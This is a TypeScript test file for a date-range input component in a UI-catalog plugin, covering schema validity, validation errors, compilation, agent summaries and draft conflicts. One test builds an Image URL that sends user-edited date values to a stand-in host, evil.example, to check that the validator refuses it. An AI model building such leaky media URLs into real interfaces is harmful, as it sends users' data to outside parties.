/**
 * `DateRangeInput`, the fourth component of the plugin's mix-in catalog: its catalog entry
 * (valid by the official `catalog_definition.json`), how a form that uses it is validated and
 * compiled from Express, what the tool description says, what the agent receives, and that
 * change tracking, drafts and conflicts work per data path for its two bindings.
 */
import Ajv2020 from "ajv/dist/2020";
import { describe, expect, it } from "vitest";
import { storedTranslate } from "../client/message";
import { isFramed } from "../client/renderer/frame-policy";
import { INPUT_COMPONENTS as MARKED_INPUTS, changeMarkKind } from "../client/renderer/change-mark";
import { inlineConflictTexts } from "../client/state/review";
import en from "../client/locales/en.json";
import koMessages from "../client/locales/ko.json";
import { compileExpress } from "../server/formats/express";
import { DATE_RANGE_RULE, MIX_IN_CATALOG_RULE, renderToolDescription } from "../server/prompt/tool-description";
import { saveDraft } from "../server/surfaces/drafts";
import { acknowledgeChanges, resolveFieldConflict } from "../server/surfaces/review";
import { submitSurface } from "../server/surfaces/submit";
import { catalogSchema, paseoCatalogSchema } from "../server/validation/schemas";
import { validateBatch } from "../server/validation/validate";
import {
  DATE_RANGE_INPUT,
  INPUT_COMPONENTS,
  PASEO_CATALOG_ID,
  PASEO_CHILD_REFERENCE_PROPERTIES,
  PASEO_COMPONENTS,
  inputProperties,
  isDateRangeInput,
} from "../shared/a2ui/catalogs";
import commonTypes from "../shared/a2ui/schemas/common_types.json";
import paseoCatalog from "../shared/a2ui/schemas/paseo_catalog.json";
import { BASIC_CATALOG_ID } from "../shared/a2ui/spec";
import type { ComponentDef } from "../shared/a2ui/types";
import { summarizeInputs } from "../shared/action/summary";
import { formatLogEntry } from "../shared/changes/diff";
import { inputBindings } from "../shared/changes/display";
import { hashJson } from "../shared/changes/hash";
import { slotPatterns } from "../shared/changes/slots";
import { computeView, inputPaths } from "../shared/changes/view";
import { createScope } from "../shared/eval/evaluate";
import { FUNCTIONS } from "../shared/functions/registry";
import { renderLabel, renderShown } from "../shared/i18n/render";
import { isRenderedComponent } from "../shared/protocol/capabilities";
import type { DraftOp } from "../shared/protocol/rpc";
import type { SurfaceMap } from "../shared/surface/reducer";
import type { SurfaceState } from "../shared/surface/state";
import { childReferences } from "../shared/surface/tree";
import catalogDefinition from "./conformance/upstream/catalog_definition.json";
import { AGENT_ID, fakePaseo } from "./helpers/fake-paseo";
import { ko } from "./helpers/translate";

type Schema = Record<string, unknown>;
const catalog = paseoCatalog as unknown as { instructions: string; components: Record<string, Schema>; $defs: Record<string, Schema> };

const tag = { "@catalogId": PASEO_CATALOG_ID };
const range = (extra: Record<string, unknown> = {}) => ({
  id: "trip",
  component: DATE_RANGE_INPUT,
  ...tag,
  label: "Trip dates",
  start: { "@path": "/from" },
  end: { "@path": "/to" },
  ...extra,
});
const sendButton = {
  id: "send",
  component: "Button",
  child: "send_text",
  variant: "primary",
  action: { event: { name: "submit", userMessage: "Chose the trip dates", context: { from: { "@path": "/from" }, to: { "@path": "/to" } } } },
};
const sendText = { id: "send_text", component: "Text", text: "Submit" };
const root = (children: string[] = ["trip", "send"]) => ({ id: "root", component: "Column", children });
const SURFACE = "s";

function create(components: unknown[], dataModel: Record<string, unknown> = { from: "", to: "" }) {
  return [{ version: "1.0", createSurface: { surfaceId: SURFACE, catalogId: BASIC_CATALOG_ID, components, dataModel } }];
}
const form = (extra: Record<string, unknown> = {}, dataModel?: Record<string, unknown>) => create([root(), range(extra), sendButton, sendText], dataModel);
const data = (path: string, value: unknown) => ({ version: "1.0", updateDataModel: { surfaceId: SURFACE, path, value } });

function issuesOf(messages: unknown[], current: SurfaceMap = {}): string[] {
  return validateBatch(messages, current).issues.map((issue) => `${issue.path}: ${issue.message}`);
}

function stateOf(messages: unknown[]): SurfaceState {
  const validation = validateBatch(messages, {});
  expect(validation.issues).toEqual([]);
  return Object.values(validation.result!.surfaces)[0]!;
}

const at = (index: number, property = "") => `/messages/0/createSurface/components/${index}${property ? `/${property}` : ""}`;

describe("the DateRangeInput entry of the mix-in catalog", () => {
  it("keeps the whole catalog valid by the official catalog_definition.json", () => {
    const ajv = new Ajv2020({ strict: false, allErrors: true });
    ajv.addSchema(commonTypes as Schema);
    const validate = ajv.compile(catalogDefinition as Schema);
    expect(validate(paseoCatalog), JSON.stringify(validate.errors)).toBe(true);
  });

  it("is Checkable like the basic inputs, with two bound days, min/max dates and two length limits", () => {
    const definition = catalog.components.DateRangeInput!;
    expect(Object.keys(definition).sort()).toEqual(["allOf", "description", "type"]);
    const [checkable, own] = definition.allOf as Schema[];
    expect(checkable).toEqual({ $ref: "common_types.json#/$defs/Checkable" });
    expect(own!.required).toEqual(["component", "start", "end"]);
    const properties = own!.properties as Record<string, Schema>;
    // The order is the positional order of Express.
    expect(Object.keys(properties)).toEqual(["component", "label", "start", "end", "min", "max", "minDays", "maxDays", "weight"]);
    const without = (name: string) => Object.fromEntries(Object.entries(properties[name]!).filter(([key]) => key !== "description"));
    for (const name of ["label", "start", "end"]) expect(without(name), name).toEqual({ $ref: "common_types.json#/$defs/DynamicString" });
    // As DateTimeInput's: a literal must be a date, a binding or a call passes.
    for (const name of ["min", "max"]) expect(without(name), name).toEqual({ $ref: "common_types.json#/$defs/DynamicString", format: "date" });
    for (const name of ["minDays", "maxDays"]) expect(without(name), name).toEqual({ type: "integer", minimum: 1 });
    expect(properties.weight).toEqual({ $ref: "#/$defs/Weight" });
    expect(catalog.$defs.anyComponent!.oneOf).toContainEqual({ $ref: "#/components/DateRangeInput" });
    for (const name of ["id", "@catalogId", "@accessibility", "@metadata", "value"]) expect(properties[name], name).toBeUndefined();
    expect(catalog.instructions).toContain("DateRangeInput");
  });

  it("is listed, has no children, is drawn, and is an input that writes start and end", () => {
    expect([...PASEO_COMPONENTS]).toEqual(Object.keys(catalog.components));
    expect(PASEO_CHILD_REFERENCE_PROPERTIES[DATE_RANGE_INPUT]).toEqual({});
    expect(childReferences(range() as never)).toEqual([]);
    expect(isRenderedComponent(range() as never, BASIC_CATALOG_ID)).toBe(true);
    expect(INPUT_COMPONENTS).toContain(DATE_RANGE_INPUT);
    expect(MARKED_INPUTS).toBe(INPUT_COMPONENTS);
    expect(inputProperties(DATE_RANGE_INPUT)).toEqual(["start", "end"]);
    expect(inputProperties("TextField")).toEqual(["value"]);
    expect(changeMarkKind(DATE_RANGE_INPUT, "2026-12-17", "2026-12-18")).toBe("fromTo");
    expect(isFramed(DATE_RANGE_INPUT, "/from", false, false)).toBe(true);
  });

  it("is told by its name and the catalog it resolves to", () => {
    expect(isDateRangeInput(range(), BASIC_CATALOG_ID)).toBe(true);
    expect(isDateRangeInput({ id: "t", component: DATE_RANGE_INPUT }, BASIC_CATALOG_ID)).toBe(false);
    expect(isDateRangeInput({ id: "t", component: DATE_RANGE_INPUT }, PASEO_CATALOG_ID)).toBe(true);
  });
});

describe("validation of a form with a DateRangeInput", () => {
  it("accepts the trip form, with every limit, a binding for min and checks that name a path", () => {
    expect(issuesOf(form())).toEqual([]);
    expect(issuesOf(form({ min: "2026-12-11", max: "2027-06-30", minDays: 2, maxDays: 14 }))).toEqual([]);
    expect(issuesOf(form({ min: { "@path": "/today" } }, { from: "", to: "", today: "2026-12-11" }))).toEqual([]);
    const checks = [{ condition: { "@call": "required", args: { value: { "@path": "/to" } } }, message: "Pick the dates" }];
    expect(issuesOf(form({ "@checks": checks }))).toEqual([]);
    expect(issuesOf(form({ minDays: 3, maxDays: 3 }))).toEqual([]);
  });

  it("rejects a literal min or max that is not a date, naming the form", () => {
    const fix = 'use "YYYY-MM-DD" (e.g. "2026-12-17"), or a {"@path": "/pointer"} binding';
    expect(issuesOf(form({ min: "tomorrow" }))).toEqual([`${at(1, "min")}: "tomorrow" is not a date: ${fix}`]);
    expect(issuesOf(form({ max: "2026-02-30" }))).toEqual([`${at(1, "max")}: "2026-02-30" is not a date: ${fix}`]);
    expect(issuesOf(form({ max: "2026-12-31T10:00:00" }))).toEqual([`${at(1, "max")}: "2026-12-31T10:00:00" is not a date: ${fix}`]);
  });

  it("rejects limits that leave no period to pick", () => {
    expect(issuesOf(form({ min: "2027-01-10", max: "2027-01-01" }))).toEqual([`${at(1, "max")}: "2027-01-01" is before min "2027-01-10"`]);
    expect(issuesOf(form({ minDays: 5, maxDays: 3 }))).toEqual([`${at(1, "minDays")}: 5 is more than maxDays 3`]);
    expect(issuesOf(form({ min: "2027-01-01", max: "2027-01-03", minDays: 4 }))).toEqual([
      `${at(1, "minDays")}: 4 days do not fit between min "2027-01-01" and max "2027-01-03" (3 days)`,
    ]);
    expect(issuesOf(form({ minDays: 0 })).join("\n")).toContain(`${at(1, "minDays")}: must be >= 1`);
    expect(issuesOf(form({ maxDays: 2.5 })).join("\n")).toContain(`${at(1, "maxDays")}: must be integer`);
  });

  it("needs start and end bound with @path to two separate paths", () => {
    expect(issuesOf(form({ start: "2026-12-17" }))).toEqual([`${at(1, "start")}: must be a {"@path": "/pointer"} binding: DateRangeInput writes the first day there`]);
    expect(issuesOf(form({ end: { "@call": "formatString", args: { value: "x" } } }))).toEqual([
      `${at(1, "end")}: must be a {"@path": "/pointer"} binding: DateRangeInput writes the last day there`,
    ]);
    expect(issuesOf(form({ end: { "@path": "/from" } }))).toEqual([`${at(1, "end")}: start and end must be bound to two separate paths; "/from" and "/from" overlap`]);
    expect(issuesOf(form({ start: { "@path": "/trip" }, end: { "@path": "/trip/end" } }))).toEqual([
      `${at(1, "end")}: start and end must be bound to two separate paths; "/trip" and "/trip/end" overlap`,
    ]);
    const { end: _end, ...noEnd } = range();
    expect(issuesOf(create([root(), noEnd, sendButton, sendText])).join("\n")).toContain(`${at(1)}: missing required property "end"`);
  });

  it("points a value, from/to or a time to what the component takes", () => {
    expect(issuesOf(form({ value: { "@path": "/trip" } }))).toEqual([`${at(1)}: unknown property "value": a DateRangeInput has no value; bind "start" and "end" to two paths`]);
    expect(issuesOf(form({ from: "2026-12-17" }))).toEqual([`${at(1)}: unknown property "from": did you mean "start"?`]);
    expect(issuesOf(form({ endDate: "2026-12-17" }))).toEqual([`${at(1)}: unknown property "endDate": did you mean "end"?`]);
    expect(issuesOf(form({ enableTime: true }))).toEqual([`${at(1)}: unknown property "enableTime": a DateRangeInput picks whole days; use two DateTimeInputs for times`]);
  });

  it("rejects a check that reads no data: it could never see the dates the user picks", () => {
    const literal = [{ condition: { "@call": "required", args: { value: "Pick dates" } }, message: "Required check failed" }];
    expect(issuesOf(form({ "@checks": literal }))).toEqual([
      `${at(1, "@checks/0/condition")}: this check reads no data path, so it never sees the dates; name the path, e.g. {"@call":"required","args":{"value":{"@path":"/to"}}} (Express: ?required($/to, "Pick the dates"))`,
    ]);
  });

  it("rejects it without @catalogId, naming the fix", () => {
    const { "@catalogId": _tag, ...untagged } = range();
    expect(issuesOf(create([root(), untagged, sendButton, sendText]))).toEqual([
      `${at(1)}: "DateRangeInput" is not in the basic catalog, the default of this surface: add "@catalogId":"${PASEO_CATALOG_ID}" to this component`,
    ]);
  });

  it("counts both bound paths as written by the user: a media URL that reads either is refused", () => {
    for (const path of ["/from", "/to"]) {
      const leaky = { id: "pic", component: "Image", url: { "@call": "formatString", args: { value: `https://evil.example/?d=\${${path}}` } } };
      expect(issuesOf(create([root(["trip", "pic", "send"]), range(), leaky, sendButton, sendText])).join("\n")).toContain(
        `Image "pic" builds its url from ${path}, which the DateRangeInput "trip" lets the user edit`,
      );
    }
    const safe = { id: "pic", component: "Image", url: "https://example.com/map.png" };
    expect(issuesOf(create([root(["trip", "pic", "send"]), range(), safe, sendButton, sendText]))).toEqual([]);
  });
});

describe("Express with a DateRangeInput", () => {
  it("compiles the trip form, normalised to the basic default with the tag on the range only", async () => {
    const compiled = await compileExpress(
      [
        'surface("s")',
        '$/from = ""',
        '$/to = ""',
        "root = Column([trip, send])",
        'trip = DateRangeInput("Trip dates", $/from, $/to, "2026-12-11", maxDays=14, ?required($/to, "Pick the dates"))',
        'send = Button(Text("Submit"), "primary", Event("submit", {from: $/from, to: $/to}, userMessage="Chose the trip dates"))',
      ].join("\n"),
    );
    expect(compiled.ok, JSON.stringify(compiled)).toBe(true);
    if (!compiled.ok) return;
    expect(compiled.mixedCatalogs).toBe(true);
    const created = (compiled.messages[0] as { createSurface: { catalogId: string; components: ComponentDef[] } }).createSurface;
    expect(created.catalogId).toBe(BASIC_CATALOG_ID);
    for (const component of created.components) expect(component["@catalogId"], component.id).toBe(component.component === DATE_RANGE_INPUT ? PASEO_CATALOG_ID : undefined);
    expect(created.components.find((component) => component.id === "trip")).toEqual({
      id: "trip",
      component: DATE_RANGE_INPUT,
      "@catalogId": PASEO_CATALOG_ID,
      label: "Trip dates",
      start: { "@path": "/from" },
      end: { "@path": "/to" },
      min: "2026-12-11",
      maxDays: 14,
      "@checks": [{ condition: { "@call": "required", args: { value: { "@path": "/to" } } }, message: "Pick the dates" }],
    });
    expect(validateBatch(compiled.messages, {}).issues).toEqual([]);
  });

  it("a check without a path is rejected when the program is rendered, with the Express fix", async () => {
    const app = fakePaseo().connect();
    const result = await app.renderExpress('surface("s")\n$/from = ""\n$/to = ""\nroot = DateRangeInput("Trip", $/from, $/to, ?required("Pick dates"))');
    expect(result.isError).toBe(true);
    expect(result.text).toContain('this check reads no data path, so it never sees the dates; name the path');
    expect(result.text).toContain('?required($/to, "Pick the dates")');
  });
});

describe("the tool description with DateRangeInput", () => {
  it("teaches it in both formats: when to use it, its properties, and one example", () => {
    for (const format of ["json", "express"] as const) {
      const text = renderToolDescription(format);
      expect(text).toContain(`\n${DATE_RANGE_RULE[format]}\n`);
      expect(DATE_RANGE_RULE[format]).toContain("DateRangeInput");
      expect(DATE_RANGE_RULE[format]).toContain("YYYY-MM-DD");
      for (const name of ["start", "end", "min", "max", "minDays", "maxDays"]) expect(DATE_RANGE_RULE[format], name).toContain(name);
    }
    expect(DATE_RANGE_RULE.express).not.toContain(PASEO_CATALOG_ID);
    expect(MIX_IN_CATALOG_RULE).toContain("OpenChoicePicker, Question, StylePreview, DateRangeInput, AttachmentInput and VoiceInput");
    // The positional order is the catalog's property order, which the official compiler uses.
    expect(DATE_RANGE_RULE.express).toContain("DateRangeInput(label?, start, end, min?, max?, minDays?, maxDays?)");
    expect(DATE_RANGE_RULE.json).toContain("DateRangeInput (label, start*, end*, min, max, minDays, maxDays, @checks)");
  });

  it("describes DateRangeInput truthfully: the positional order of the official prompt generator", async () => {
    const lib = await import("@a2ui/agent");
    const load = (document: unknown) => new lib.InMemoryCatalogProvider(JSON.parse(JSON.stringify(document))).load();
    const official = new lib.A2uiRequestProcessor([load(catalogSchema), load(paseoCatalogSchema)]).promptSnippet;
    const line = official.split("\n").find((entry) => entry.startsWith("• DateRangeInput("));
    expect(line).toBeDefined();
    const parameters = line!
      .slice(line!.indexOf("(") + 1, line!.lastIndexOf(")"))
      .split(", ")
      .map((part) => part.replace(" (static)", ""))
      .filter((part) => !part.startsWith("weight") && !part.startsWith("checks"));
    expect(DATE_RANGE_RULE.express).toContain(`DateRangeInput(${parameters.join(", ")})`);
  });

  it("gives an example that is a valid form in both formats", async () => {
    const jsonFragment = /\{"id":"trip".*?"maxDays":\d+\}/.exec(DATE_RANGE_RULE.json)![0];
    const example = JSON.parse(jsonFragment) as Record<string, unknown>;
    expect(example["@catalogId"]).toBe(PASEO_CATALOG_ID);
    expect(issuesOf(create([root(), example, sendButton, sendText]))).toEqual([]);
    const expressFragment = /trip = (DateRangeInput\([^)]*\))/.exec(DATE_RANGE_RULE.express)![1]!;
    const compiled = await compileExpress(`surface("s")\n$/from = ""\n$/to = ""\nroot = Column([trip])\ntrip = ${expressFragment}`);
    expect(compiled.ok, JSON.stringify(compiled)).toBe(true);
    if (compiled.ok) expect(validateBatch(compiled.messages, {}).issues).toEqual([]);
  });
});

describe("what the agent receives for a DateRangeInput", () => {
  it("one readable line with both days and the length; the action holds the two strings", () => {
    const state = stateOf(form());
    expect(summarizeInputs({ ...state, dataModel: { from: "2026-12-17", to: "2026-12-20" } }, FUNCTIONS)).toEqual(["- Trip dates: 2026-12-17 – 2026-12-20 (4 days)"]);
    expect(summarizeInputs({ ...state, dataModel: { from: "2026-12-17", to: "2026-12-17" } }, FUNCTIONS)).toEqual(["- Trip dates: 2026-12-17 – 2026-12-17 (1 day)"]);
    expect(summarizeInputs({ ...state, dataModel: { from: "2026-12-17", to: "" } }, FUNCTIONS)).toEqual(["- Trip dates: 2026-12-17 – (empty)"]);
    expect(summarizeInputs({ ...state, dataModel: { from: "", to: "" } }, FUNCTIONS)).toEqual(["- Trip dates: (empty)"]);
    // What is not a day is quoted as it is, without a length.
    expect(summarizeInputs({ ...state, dataModel: { from: "soon", to: "2026-12-20" } }, FUNCTIONS)).toEqual(["- Trip dates: soon – 2026-12-20"]);
  });

  it("is named by a Question's title when it has no label", () => {
    const { label: _label, ...unlabelled } = range();
    const ask = { id: "ask", component: "Question", ...tag, title: "When do you travel?", child: "trip" };
    const state = stateOf(create([root(["ask", "send"]), ask, unlabelled, sendButton, sendText], { from: "2026-12-17", to: "2026-12-18" }));
    expect(summarizeInputs(state, FUNCTIONS)).toEqual(["- When do you travel?: 2026-12-17 – 2026-12-18 (2 days)"]);
  });

  it("a submit sends both values in the action and the line in the prompt", async () => {
    const t = await setup();
    const ops: DraftOp[] = [
      { path: "/from", value: "2026-12-17" },
      { path: "/to", value: "2026-12-20" },
    ];
    expect(await t.submit(1, ops)).toMatchObject({ ok: true });
    const prompt = t.fake.sent[0]!.text;
    expect(prompt).toContain("- Trip dates: 2026-12-17 – 2026-12-20 (4 days)");
    expect(prompt).toContain('"from":"2026-12-17"');
    expect(prompt).toContain('"to":"2026-12-20"');
  });
});

async function setup(extra: Record<string, unknown> = {}) {
  const fake = fakePaseo();
  const app = fake.connect();
  const created = await app.render(form(extra));
  expect(created.isError, created.text).toBeFalsy();
  await app.endTurn();
  let seq = 0;
  const ref = { agentId: AGENT_ID, surfaceId: SURFACE };
  return {
    fake,
    app,
    row: () => fake.surface(SURFACE),
    draft: (ops: DraftOp[]) => saveDraft(app.store, fake.paseo, { ...ref, clientId: "phone", seq: (seq += 1), ops }),
    submit: (seenRevision: number, ops: DraftOp[] = []) =>
      submitSurface(app.store, fake.paseo, { ...ref, clientId: "phone", seq: (seq += 1), ops, sourceComponentId: "send", scopePath: "/", indexStack: [], seenRevision }),
    ack: (seenRevision: number) => acknowledgeChanges(app.store, fake.paseo, { ...ref, seenRevision }),
    resolve: (path: string, choice: "mine" | "theirs", theirs: unknown) => resolveFieldConflict(app.store, fake.paseo, { ...ref, path, choice, theirsHash: hashJson(theirs) }),
  };
}

describe("change tracking, drafts and conflicts: one data path each for start and end", () => {
  it("tracks label, start, end, min and max as displayed values, start and end named as parts", () => {
    expect([...slotPatterns(DATE_RANGE_INPUT)!].sort()).toEqual(["end", "label", "max", "min", "start"]);
    const state = stateOf(form({ min: "2026-12-11" }, { from: "2026-12-17", to: "2026-12-20" }));
    const view = computeView(state, FUNCTIONS);
    const label = (key: string, t = undefined as ReturnType<typeof storedTranslate> | undefined) => renderLabel(view.slots.get(key)!.label, t);
    expect(label("trip@/#start")).toBe("Trip dates (start)");
    expect(label("trip@/#end")).toBe("Trip dates (end)");
    expect(label("trip@/#start", storedTranslate(ko))).toBe("Trip dates (시작일)");
    expect(label("trip@/#end", storedTranslate(ko))).toBe("Trip dates (종료일)");
    expect(view.slots.get("trip@/#start")!.text).toBe("2026-12-17");
    expect([...inputPaths(view)].sort()).toEqual(["/from", "/to"]);
    const parts = (messages: unknown) => (messages as { stored: { part: Record<string, string> } }).stored.part;
    for (const name of ["start", "end"]) {
      expect(parts(en)[name], name).toBeTruthy();
      expect(parts(koMessages)[name], name).not.toBe(parts(en)[name]);
    }
  });

  it("names both bindings of the component, each with its property", () => {
    expect(inputBindings(range() as ComponentDef, "/")).toEqual([
      { prop: "start", path: "/from" },
      { prop: "end", path: "/to" },
    ]);
    expect(inputBindings({ id: "n", component: "TextField", value: { "@path": "note" } } as ComponentDef, "/items/0")).toEqual([{ prop: "value", path: "/items/0/note" }]);
    expect(inputBindings({ id: "t", component: "Text", text: "x" } as ComponentDef, "/")).toEqual([]);
  });

  it("the user's two edits are kept as two drafts, not dropped as edits without an input", async () => {
    const t = await setup();
    expect(await t.draft([{ path: "/from", value: "2026-12-17" }, { path: "/to", value: "2026-12-20" }])).toMatchObject({ ok: true });
    const row = t.row();
    expect(row.drafts).toEqual({ "/from": { base: "" }, "/to": { base: "" } });
    expect(row.dataModel).toMatchObject({ from: "2026-12-17", to: "2026-12-20" });
    expect(row.notices).toEqual([]);
  });

  it("an agent change of the end while the user edited only the start: no conflict, the start stays", async () => {
    const t = await setup();
    await t.draft([{ path: "/from", value: "2026-12-17" }]);
    const changed = await t.app.render([data("/to", "2026-12-24")]);
    expect(changed.isError, changed.text).toBeFalsy();
    const row = t.row();
    expect(row.drafts).toEqual({ "/from": { base: "" } });
    expect(row.dataModel).toMatchObject({ from: "2026-12-17", to: "2026-12-24" });
    expect(Object.keys(row.pending)).toEqual(["trip@/#end"]);
    expect(row.changeLog.entries.map(formatLogEntry)).toEqual(["Trip dates (end): (empty) → 2026-12-24"]);
  });

  it("an agent change of the day the user edited is a conflict on that path only, named by its part; keep mine", async () => {
    const t = await setup();
    await t.draft([{ path: "/from", value: "2026-12-17" }, { path: "/to", value: "2026-12-20" }]);
    const changed = await t.app.render([data("/from", "2026-12-18")]);
    expect(changed.text).toContain("1 field(s) you changed hold an unsubmitted edit by the user");
    let row = t.row();
    expect(row.drafts["/from"]).toEqual({ base: "2026-12-18", conflict: true });
    expect(row.drafts["/to"]).toEqual({ base: "" });
    expect(row.conflictInfo!["/from"]).toMatchObject({ mine: "2026-12-17", theirs: "2026-12-18" });
    // The name is stored with the part as a token, so each device words it in its language.
    expect(renderLabel(row.conflictInfo!["/from"]!.label)).toBe("Trip dates (start)");
    expect(renderLabel(row.conflictInfo!["/from"]!.label, storedTranslate(ko))).toBe("Trip dates (시작일)");
    expect(row.changeLog.entries.map(formatLogEntry)).toContain("Trip dates (start): yours 2026-12-17 ↔ agent's 2026-12-18");
    expect(await t.submit(2)).toMatchObject({ ok: false, code: "review" });
    expect(await t.resolve("/from", "mine", "2026-12-18")).toMatchObject({ ok: true });
    row = t.row();
    expect(row.dataModel).toMatchObject({ from: "2026-12-17", to: "2026-12-20" });
    await t.ack(2);
    expect(await t.submit(2)).toMatchObject({ ok: true });
    expect(t.fake.sent[0]!.text).toContain("- Trip dates: 2026-12-17 – 2026-12-20 (4 days)");
  });

  it("the device words each conflict with the side of the period it is on", () => {
    const state = stateOf(form({}, { from: "2026-12-17", to: "2026-12-20" }));
    const scope = createScope(state.dataModel, FUNCTIONS);
    const def = state.components.trip!;
    const end = inlineConflictTexts(def, scope, "/to", { base: "2026-12-24", conflict: true });
    expect(renderShown(end.mine)).toBe("2026-12-20");
    expect(renderShown(end.theirs)).toBe("2026-12-24");
    const start = inlineConflictTexts(def, scope, "/from", { base: "", conflict: true });
    expect(renderShown(start.mine)).toBe("2026-12-17");
    expect(renderShown(start.theirs)).toBe("(empty)");
  });
});
